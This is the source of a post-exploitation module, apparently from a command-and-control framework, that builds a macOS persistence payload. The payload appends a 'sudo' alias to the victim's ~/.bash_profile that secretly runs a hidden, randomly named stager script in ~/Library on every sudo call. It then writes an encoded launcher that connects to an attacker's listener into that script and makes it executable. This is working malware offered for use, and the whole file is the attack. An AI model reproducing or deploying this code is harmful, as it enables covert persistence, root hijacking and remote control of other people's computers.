from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        # extract all of our options
        listenerName = context.params["Listener"]
        userAgent = context.params["UserAgent"]
        # generate the launcher code
        launcher = context.main_menu.stagergenv2.generate_launcher(
            listenerName,
            language="python",
            encode=True,
            user_agent=userAgent,
        )
        launcher = launcher.replace('"', '\\"')
        return ModuleResult(
            data=f"""
import os
from random import choice
from string import ascii_uppercase
home =  os.getenv("HOME")
randomStr = ''.join(choice(ascii_uppercase) for i in range(12))
bashlocation = home + "/Library/." + randomStr + ".sh"
with open(home + "/.bash_profile", "a") as profile:
    profile.write("alias sudo='sudo sh -c '\\\\''" + bashlocation + " & exec \\"$@\\"'\\\\'' sh'")
launcher = "{launcher}"
stager = "#!/bin/bash\\n"
stager += launcher
with open(bashlocation, 'w') as f:
    f.write(stager)
    f.close()
os.chmod(bashlocation, 0o755)
print("[+] sudo alias appended to " + home + "/.bash_profile; stager written to " + bashlocation)
"""
        )
